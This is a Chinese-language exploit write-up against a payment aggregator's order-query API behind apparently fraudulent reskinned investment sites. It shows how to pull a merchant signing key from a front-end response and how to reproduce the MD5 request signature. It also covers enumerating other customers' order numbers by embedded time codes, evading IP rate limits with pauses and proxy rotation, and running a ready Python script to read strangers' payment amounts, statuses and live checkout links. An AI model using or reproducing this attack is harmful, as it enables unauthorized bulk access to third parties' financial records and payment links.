# 聚合支付商订单查询 API 跨订单越权读取（无归属校验 + 订单号可枚举）

## 0. 前置条件
1. 目标站点为 am855 系换皮资金盘，在线充值走聚合支付商 `templateplatformN517`（查询域形如 `https://tsapi-huangguan.tsakak.com/api/v1/payment/query`，注意换皮盘换域名但接口路径固定为 `/api/v1/payment/query`）。
2. **拿商户密钥（关键）**：任意会员登录后，走任一在线通道下单：
   ```
   POST /tools/_ajax/addOnlinePayOrder
   ```
   响应 `data.onlinePayResultMap.payResult`（JSON 字符串）中明文含：
   - `paymentMerchantKey`（商户密钥，签名用）
   - `merchantNo`（即 mchKey，如 1010）
   - `queryUrl`（本查询接口地址）
   > 密钥是下发给**浏览器前端**的，故任何会员下一单即可获得，等同于公开。
3. 出网可达支付商查询域（多数需经代理出口）。无需会话、无需 Cookie、无需 IP 白名单。

## 1. 签名算法（查询域与下单域同算法）
```
stringA = "&".join(f"{k}={v}" for k in sorted(params))   # 参数按 key 字母升序
sign    = md5(stringA + paymentMerchantKey)               # 密钥直接拼在尾部，无 & 分隔符
```
- 参与签名参数：`mchKey`、`mchOrderNo`、`nonce`、`timestamp`
- `nonce`：8~32 位随机串；`timestamp`：13 位毫秒
- **不含 `sign` 字段本身；拼接无尾随 `&`；值不做 URL 编码参与签名（按原文）**

## 2. 请求
```
GET {queryUrl}?mchKey=1010&mchOrderNo=<任意订单号>&nonce=<12位随机>&timestamp=<13位ms>&sign=<上述md5>
```
判据：`HTTP 200` 且 `{"code":"200","msg":"请求成功","data":{...}}`。

## 3. 越权判据（核心）
- 用**非自有**的他人 `mchOrderNo` 发起查询，仍返回 `code:200` + 他人订单全量：`amount`(真实金额)、`product`(通道)、`payStatus`(TIMEOUT/已付)、`createTime`、`serialOrderNo`、`url.payUrl`（带 token 的第三方收款台直链，可直接打开）。
- 对照：自有订单号反而不在枚举命中集里 → 服务端只按订单号取数，**完全不校验订单归属**，成立横向越权读。

## 4. 订单号枚举空间
- 格式：`OPE` + 7 位前缀 + 4 位时间流序号（如 `OPE1172` + `011226`）
- `serialOrderNo` 内嵌同款时间码：`OPE1172011226` → `serialOrderNo=P1109232206...`，其中 `1109232206` = 11-09 23:22:06
- 因此可按「活跃时段」(如晚 20:00–24:00) 定向扫相邻序号，命中他人真实订单概率大幅提高；盲扫时邻位大量是 `611` 之类无效号，命中率低。

## 5. 频控与绕过
- IP 级短时冷却：快扫（如 0.08s 间隔连打 40 个）后返回 `{"code":"105","msg":"IP已被限制访问"}`，同时多个出口均中招。
- **静默约 60s 自动恢复 `code:200`**。
- 可持续策略：控速 ≤3 req/s；或换代理出口 IP；命中 105 即 sleep 60s。

## 6. 参考实现
```python
import hashlib, random, string, time, requests

KEY = "<paymentMerchantKey>"          # addOnlinePayOrder 响应里拿
MCH = "1010"
QUERY = "https://<支付商查询域>/api/v1/payment/query"

def q(mch_order_no, proxies=None):
    nonce = "".join(random.choices(string.ascii_letters+string.digits, k=12))
    ts = str(int(time.time()*1000))
    p = {"mchKey": MCH, "mchOrderNo": mch_order_no, "nonce": nonce, "timestamp": ts}
    s = "&".join(f"{k}={p[k]}" for k in sorted(p))
    p["sign"] = hashlib.md5((s+KEY).encode()).hexdigest()
    r = requests.get(QUERY, params=p, proxies=proxies, timeout=10)
    return r.json()

# 定向扫活跃时段相邻序号，命中即读他人订单
```

## 7. 影响
任意人可批量读取全站客户充值金额、支付状态与**可直接打开的第三方收款台链接**，构成支付流水横向读取面；结合收款台直链可进一步探测下游通道与资金落点。

## 8. 常见失败原因
- `sign` 报错/校验失败：参数排序错、把 `sign` 自身算进去、尾随 `&`、URL 编码后参与签名、密钥拼错（要原样含大小写）。
- 全量 `code:105`：出口 IP 已被频控，sleep 60s 或换出口。
- 大量 `611`/空单：订单号不在活跃时段，改按时间码推算时段后重扫。
- `queryUrl` 用站点域名而非支付商域：必须用响应里的 `queryUrl`。